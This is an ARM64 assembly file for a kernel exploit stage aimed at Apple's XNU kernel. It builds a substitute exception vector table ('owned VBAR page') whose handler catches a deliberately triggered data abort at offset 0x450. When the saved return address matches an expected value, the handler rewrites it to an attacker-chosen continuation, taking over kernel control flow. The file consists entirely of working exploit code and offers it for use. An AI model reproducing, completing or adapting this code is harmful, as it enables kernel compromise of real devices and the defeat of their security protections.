/* Owned VBAR page for a deliberately faulting XNU fallthrough.
 * Install at target_pa + 0x1800, after the 2 KiB TTBR0 L1 table.
 * Literals at +0x70/+0x78 must be filled with same-boot expected ELR
 * (signed MSR VA + 4) and physical identity continuation VA.
 */
    .section .text.v71_vector, "ax", %progbits
    .balign 2048
    .global v71_vector_start
v71_vector_start:
    b .Lhandle
.Lhandle:
    mrs x16, esr_el1
    lsr x16, x16, #26
    cmp x16, #0x25            /* same-EL data abort */
    b.ne .Lpark
    mrs x16, far_el1
    cmp x16, #0x450           /* x3=0, XNU ldr [x3,#0x450] */
    b.ne .Lpark
    mrs x16, elr_el1
    ldr x9, .Lexpected_elr
    cmp x16, x9
    b.ne .Lpark
    ldr x16, .Lcontinuation
    msr elr_el1, x16
    isb
    eret
.Lpark:
    wfe
    b .Lpark
    .org 0x70
.Lexpected_elr:
    .quad 0
.Lcontinuation:
    .quad 0
    .org 0x80
    b .Lhandle
    .org 0x100
    b .Lhandle
    .org 0x180
    b .Lhandle
    .org 0x200
    b .Lhandle
    .org 0x280
    b .Lhandle
    .org 0x300
    b .Lhandle
    .org 0x380
    b .Lhandle
    .org 0x400
    b .Lhandle
    .org 0x480
    b .Lhandle
    .org 0x500
    b .Lhandle
    .org 0x580
    b .Lhandle
    .org 0x600
    b .Lhandle
    .org 0x680
    b .Lhandle
    .org 0x700
    b .Lhandle
    .org 0x780
    b .Lhandle
    .org 0x800
    .section .note.GNU-stack, "", %progbits
